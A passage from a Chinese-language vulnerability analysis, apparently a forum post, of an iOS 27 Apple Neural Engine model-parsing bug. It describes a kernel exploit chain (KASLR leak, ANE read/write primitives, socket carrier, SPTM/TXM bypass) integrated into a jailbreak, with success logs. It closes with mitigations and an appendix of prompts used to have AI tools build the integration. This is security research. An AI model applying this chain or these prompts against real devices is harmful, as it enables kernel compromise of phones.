6.  **持久化 socket carrier**：在初始化阶段通过 ANE 读取当前进程、页表、物理 aperture 和 Unix socket 对象，构造包含 `mbuf` 头的 app 页面，并用一次 ANE max 写修改 `socket + 0x90` 的 receive queue tail，使 socket 在后续操作中最多 8 字节地读写任意内核地址。初始化结束后停止 ANE，后续读写只走 socket； `krw_deinit` 会恢复 receive queue 并清理 fd / 映射。

动态分析中最终验证的 Dopamine 日志显示，这套原语在完成 KASLR 后能够持续工作，并成功进入后续的 SPTM/TXM 绕过阶段：

```
[Terminus] KRW ready: slide=0x0000000044d7c000 base=0xfffffff04bd88000
[momentarius] target_pte: 0x4600008825a8603
[momentarius] PTE LANDED after 7609 ms
[jbselftest] exploit=ok
[jbselftest] physrw=ok
[jbselftest] elevate=ok uid=0 gid=0
```

##### SPTM/TXM 绕过与完整越狱

在 iOS 27.2 A13 设备上，内核利用之后还需要完成 SPTM/TXM 绕过才能稳定构建物理读写和完整越狱环境。本文集成方案采用 momentarius 的思路：

-   以 `gSystemInfo.kernelConstant.cpuTTEP` 作为物理根，结合 `phystokv` 得到根虚拟地址；
-   通过 `gfx_find_ttbr_alias` 查找 TTBR 映射别名；
-   建立共享 L3 表的 pipe-page window pool、self-referential L3 mapping；
-   通过 GPU power cycle 等待 PTE 落地（日志中 `PTE LANDED after 7609 ms` ）；
-   使用多窗口验证物理写，随后以 `gPrimitives.physwritebuf` 接入 Dopamine；
-   通过 `libjailbreak_physrw_pte_init` 、 `elevatePrivileges` 完成 uid/gid、sandbox 与 `CS_PLATFORM_BINARY` ；
-   继续执行 bootstrap、BaseBin TrustCache、launchdhook 注入、protection、fakelib、Sileo 修复、LaunchServices/uicache 适配、ucred borrow/hash 适配和用户态重启。

这套流程还把若干 iOS 27 特有的工程问题一并解决，包括：

-   测试线程生命周期导致的 launch watchdog / 二次 `sbflush` panic；
-   bootstrap rootless 解压布局与错误处理；
-   Sileo 2.5.1 executable 与 `giveMeRoot` 替换、trustcache、 `dhinakg-keyring` 、Sileo package lists 权限；
-   iOS 27 LaunchServices 废弃 `registerApplicationDictionary:` 后的 `uicache` 注册适配；
-   `ucred` 内容 hash 场景下通过 `proc_ucred_borrow/return` 借用 launchd root ucred；
-   `csadhoc_fix_executable` 为缺少 TeamID 的 ad-hoc Mach-O 补 `CS_ADHOC` ；
-   WLAN/蜂窝权限写入 `CellularUsage.db` 。

### 4\. 利用思路

#### 1\. 利用条件

-   设备运行受影响的 iOS 27.0–27.2.1；
    
-   攻击者具备在设备上执行普通应用代码的能力（例如安装应用）；
    
-   应用能够通过 ANE 私有接口加载 HWX 模型；
    
-   利用需要精确匹配的 kernelcache，才能恢复 KASLR 并推导内核布局；
    
-   ANE 利用依赖硬件 ANE subtype 与推导几何，未知布局会 fail closed；
    
-   若进一步实现完整越狱，还需要：
    
    -   目标设备的 SPTM/TXM 绕过（本文方案为 momentarius）；
    -   Dopamine / BaseBin 等越狱基础设施；
    -   设备处于解锁、前台状态以完成 Terminus 初始化。

#### 2\. 利用过程

完整利用流程如下：

```

  The "iframe" tag is not supported by your browser.
```

各阶段说明：

1.  **KASLR**：通过 decmpfs / LZFSE 截断流泄露 free-list 页，重复线程 park 和内存压力制造 frame chain，用精确 kernelcache 中的返回地址候选投票得到 slide。
2.  **ANE 写原语**：用非法 `PlanarMap` plane ID 触发 `populateBindIO` 栈越界；通过成对 plane 的 assignment / additive 字段实现 64 位写入；构造 zero、max、exact 写。
3.  **ANE 读原语**：通过 `host_statistics64(HOST_VM_INFO64)` 缓存重定向和 relay 解码读取内核内存。
4.  **持久化 KRW**：利用 ANE 原语完成页表遍历、物理 aperture 映射和 socket mbuf 伪造，之后只通过 socket 读写内核。
5.  **momentarius**：解决 iOS 27 A13 上 SPTM/TXM 环境下的物理读写问题；通过 GPU 电源循环等待 PTE 写入可见，随后提供可靠的物理写窗口。
6.  **Dopamine 完整链路**：
    -   `buildPhysRWPrimitive` 建立 physrw；
    -   `elevatePrivileges` 获取 root、解除 sandbox 并设置平台二进制；
    -   创建 rootless bootstrap，安装 BaseBin；
    -   加载 BaseBin TrustCache；
    -   注入 launchdhook；
    -   建立 fakelib；
    -   修复 Sileo 并完成 LaunchServices 注册；
    -   触发用户态重启，验证越狱状态保持。

#### 3\. 攻击向量

-   **本地应用攻击**：攻击者只需安装一个普通应用，即可在应用沙箱内触发 ANE 模型加载路径，无需特殊系统权限或内核入口。
-   **恶意 HWX 模型**：漏洞由模型文件中的 `PlanarMap` 属性控制，攻击者可通过修改合法模型模板中的 plane ID、assignment、additive 等字段构造恶意模型。
-   **影响升级路径**：ANE 越界写先转化为有限的内核写原语，再借助正常 kernel copyout 路径得到内核读，最终形成持久化 socket KRW；这使单一 ANE 模型解析漏洞升级为完整内核读写能力，并可进一步接入越狱链。
-   **非远程攻击**：该漏洞的触发需要本地代码执行和 ANE 模型加载，不构成直接的网络远程攻击面；但在“安装不可信应用”或“应用处理不可信模型”的场景下风险显著。

* * *

## 四、缓解措施

1.  **官方修复**  
    升级至 iOS 27.3 beta 1（ `24C5037i` ）或更高版本。Apple 在 `HandleOperationCommand` 的属性 `0x581` 反序列化路径中增加了 plane ID 范围校验，拒绝 `>= 4` 的值。
    
2.  **代码层防御**
    
    -   在所有消费 `RtRuntimePlanarMapOperationDescriptionPrivate::planeID` 的位置增加 `<= 3` 校验；
    -   仅在反序列化入口检查并不足够， `populateBindIO` 仍应自行验证 plane ID；
    -   对 HWX 模型的反序列化采用严格 schema 和边界检查。
3.  **设备与运行时检测**
    
    -   检查 `AppleH11ANEInterface` 中是否仍存在 `CMP W23, #0x581` 后直接 `STR W22, [X26,#0x84]` 的无校验模式，以及 `populateBindIO` 中 `LDR W16,[X1,#0x84]; LSL #2; ADD base,W16,SXTW` 的无界索引序列；
    -   审计应用容器中可疑的 `.hwx` 模板、 `lzfse_short_block.*` 、 `krw-slide-cache.plist` 、 `bulk_session.open` 等文件；
    -   在受管设备上限制不可信应用使用 ANE 私有框架、加载自定义模型或写入相关缓存目录。
4.  **越狱链相关加固**
    
    -   SPTM/TXM、trustcache、LaunchServices、ucred hash 等防护提升了完整越狱链的实现门槛；
    -   但 ANE 漏洞仍可单独提供内核读写，因此不能仅依赖越狱链中的其他环节来阻止该漏洞本身。

* * *

## 五、参考文献

1.  Revealer-team/Terminus： [https://github.com/Revealer-team/Terminus](https://github.com/Revealer-team/Terminus)
2.  Terminus README（漏洞说明、primitive 与 KASLR 说明）： [https://github.com/Revealer-team/Terminus/blob/main/readme.md](https://github.com/Revealer-team/Terminus/blob/main/readme.md)
3.  Terminus 本地分析文档： `analysis/iphone12,5_24b119/terminus_ane_ios27.2_24b119.md`
4.  opa334/Dopamine： [https://github.com/opa334/Dopamine](https://github.com/opa334/Dopamine)
5.  opa334/XPF： [https://github.com/opa334/XPF](https://github.com/opa334/XPF)
6.  opa334/ChOma： [https://github.com/opa334/ChOma](https://github.com/opa334/ChOma)
7.  Procursus / Sileo / uikittools 相关源码与文档
8.  Alfie CG / libgrabkernel2： [https://github.com/alfiecg24/libgrabkernel2](https://github.com/alfiecg24/libgrabkernel2)
9.  wh1te4ever / darksword-kexploit-fun： [https://github.com/wh1te4ever/darksword-kexploit-fun](https://github.com/wh1te4ever/darksword-kexploit-fun)
10.  Siguza / libkrw： [https://github.com/Siguza/libkrw](https://github.com/Siguza/libkrw)
11.  Apple iOS 27.3 beta 1 安全更新说明（ `24C5037i` ，修复 ANE HWX plane ID 越界）

* * *

> 备注：本文涉及的分析样本、IDA 地址与日志分别对应 27.2 `24B119` 与本地对比样本 27.3 `24C69` ；不同 boot 的 KASLR slide 会变化，文中的具体 slide 仅用于说明该轮运行结果。

* * *

## 附录：DeepSeek 与 OpenCode 辅助分析说明

### 1\. 使用方式与边界

本文的漏洞分析、工程整合、真机调试和文章整理过程中使用了 **DeepSeek** （模型）与 **OpenCode** （编码代理/工具链）作为辅助工具，主要用于：

-   阅读和分析 Terminus、Dopamine、XPF、momentarius、libjailbreak 等源码树，梳理现有接口和调用关系；
-   在本地 IDA Pro MCP、 `ipsw` 解包结果和 kernelcache 样本中检索符号、函数地址及反汇编差异；
-   起草、修改和重构 Terminus / momentarius / XPF / Dopamine 的适配代码；
-   根据编译错误和真机日志提出排查方向，并在修改后重新构建验证；
-   整理分析记录、生成 Markdown 文章初稿和 README。

其中，漏洞利用的原始思路和核心原语来自 Terminus 项目及其公开分析；AI 工具不替代样本验证和真机测试。文中的函数地址、补丁 diff、样本哈希和真机日志均通过本地反汇编、编译结果及设备运行记录进行复核，AI 生成的代码和文字由人工审查后决定是否采用。

### 2\. 主要提示词（按阶段整理）

以下为实际工作过程中使用的主要提示词/任务描述，按阶段整理，路径和部分表述做了统一。

#### 阶段一：漏洞机制与样本分析

```
阅读 Terminus 的分析文档、README、源码和 resources/*.hwx，
结合 IDA Pro 对 iOS 27.2 (24B119) 的 com.apple.driver.AppleH11ANEInterface 进行分析。
定位 HandleOperationCommand 处理属性 0x581 的代码，以及 populateBindIO 使用
plane ID 索引栈数组的代码；给出函数地址、关键汇编、数据结构偏移和触发条件。
对比 iOS 27.3 (24C69) 的同一函数，确认 Apple 修复点及补丁指令序列。
不要猜测未验证的 CVE 编号或 CVSS 评分。
```

#### 阶段二：将 Terminus 集成进 Dopamine

```
将 /Volumes/T7/Github/Terminus 的漏洞利用完整整合进 /Volumes/T7/Github/Dopamine。
要求：
1. 新增 Terminus kernel exploit framework，作为 Dopamine exploit target，priority 1200，
   支持 iOS 27.0-27.2.1，设备列表包含 iPhone12,5；
2. 接入 KASLR 泄露、ANE KRW、持久化 socket carrier，以及 klocate/kread/kwrite 等接口；
3. 为 XPF 增加 iOS 27 SPTM/TXM 支持，保持其他系统版本路径不回归；
4. 先检查现有 exploit 接口和构建配置，再实现改动并说明修改文件。
```

#### 阶段三：适配 momentarius 和 iOS 27 用户态

```
在 A13 iOS 27.2 的 SPTM/TXM 环境下适配 momentarius：
使用 cpuTTEP + phystokv 获取根地址，查找 TTBR alias，建立共享 L3 window pool
和 self-referential mapping，处理 GPU power cycle 后的 PTE 可见性，并保留多窗口验证写。

同时移植和修复 iOS 27 用户态问题：
- ucred_content_is_hashed 下的 proc_ucred_borrow/return；
- csadhoc_fix_executable 补充 CS_ADHOC；
- uicache/LaunchServices 应用注册；
- Sileo executable/giveMeRoot、trustcache、keyring、package lists 权限；
- bootstrap 解压布局与 WLAN/蜂窝权限。
```

#### 阶段四：构建、安装和真机日志排查

```
构建 BaseBin 和 Dopamine App，使用 devicectl 安装到 iPhone 11 Pro Max（iOS 27.2 24B119）。
将匹配的 kernelcache、sptm.img4、txm.img4 放入应用 Documents 目录，
运行 terminus-selftest、terminus-state 和 terminus-jb-selftest finalize。
根据控制台日志定位 watchdog、panic、bootstrap 解压、Sileo 启动、uicache 注册、
launchd ucred 等问题；修改代码后重新构建并复测，直到用户态重启后状态保持。
```

### 3\. 操作过程

1.  **资料收集与静态分析**
    
    -   读取 `readme.md` 、 `analysis/iphone12,5_24b119/terminus_ane_ios27.2_24b119.md` 和 Terminus 源码；
    -   通过本地 IDA Pro MCP / `ipsw` 解包结果，对 27.2 `24B119` 和 27.3 `24C69` 的 `AppleH11ANEInterface` 进行反汇编和伪代码对比；
    -   定位 `HandleOperationCommand` 属性 `0x581` 写入点和 `populateBindIO` 无界索引，并核对函数地址、文件偏移和补丁 diff。
2.  **Dopamine 工程结构梳理**
    
    -   阅读 `DOJailbreaker` 、exploit target 列表、XPF、momentarius、libjailbreak、launchdhook 和 rootlesshooks；
    -   确定 Terminus 的 framework 接口、target 接入点、资源打包方式和运行时文件路径。
3.  **内核利用与 SPTM/TXM 适配**
    
    -   迁移 Terminus 的 KASLR、ANE 读写、HWX 模板和 `krw_*` 接口；
    -   在 XPF 中增加 iOS 27.2 `arm_vm_init` 的 `cpu_ttep` fallback 及 `pid_hash` 解析；
    -   在 momentarius 中实现 `cpuTTEP` + `phystokv` 、TTBR alias、L3 window pool、self-ref mapping、GPU power cycle PTE 等待和多窗口物理写；
    -   根据构建报错和真机日志反复修改，保持旧版本路径不变。
4.  **iOS 27 用户态链路修复**
    
    -   增加 `ucred_content_is_hashed` 、 `proc_ucred_borrow` / `proc_ucred_return` ，调整 launchdhook root/drop_root；
    -   实现 `csadhoc_fix_executable` 并接入 trustcache 路径；
    -   更新 `uicache` / LaunchServices 注册逻辑和 rootlesshooks；
    -   修复 bootstrap 解压布局、Sileo 2.5.1、 `dhinakg-keyring` 、package lists 权限和 `CellularUsage.db` WLAN/蜂窝权限；
    -   调整 selftest 到 UI 启动后的后台线程，避免 launch watchdog 导致进程退出和 socket carrier 清理 panic。
5.  **构建与真机验证**
    
    -   使用 Theos 构建 BaseBin，使用 Xcode 27.2 构建 Dopamine App；
    -   通过 `devicectl` 安装 App，并复制 `kernelcache` 、 `sptm.img4` 、 `txm.img4` 到应用容器；
    -   冷启动运行 `terminus-selftest` 验证 KASLR 与 KRW；
    -   运行 `terminus-jb-selftest finalize` 完成完整越狱链路，日志中 `exploit` 、 `physrw` 、 `bootstrap` 、 `trustcache` 、 `launchdhook` 、 `fakelib` 、 `finalize` 等步骤均为 `ok` ；
    -   用户态重启后使用 `terminus-state` 确认 `jailbroken=1` 、 `bootstrapped=1` 、 `jbroot=1` ，并确认 Sileo 2.5.1 已注册并可启动。

[#漏洞分析](https://bbs.kanxue.com/forum-150-1-153.htm) [#漏洞利用](https://bbs.kanxue.com/forum-150-1-154.htm) [#补丁对比](https://bbs.kanxue.com/forum-150-1-164.htm) [#Mac&iOS](https://bbs.kanxue.com/forum-150-1-163.htm)
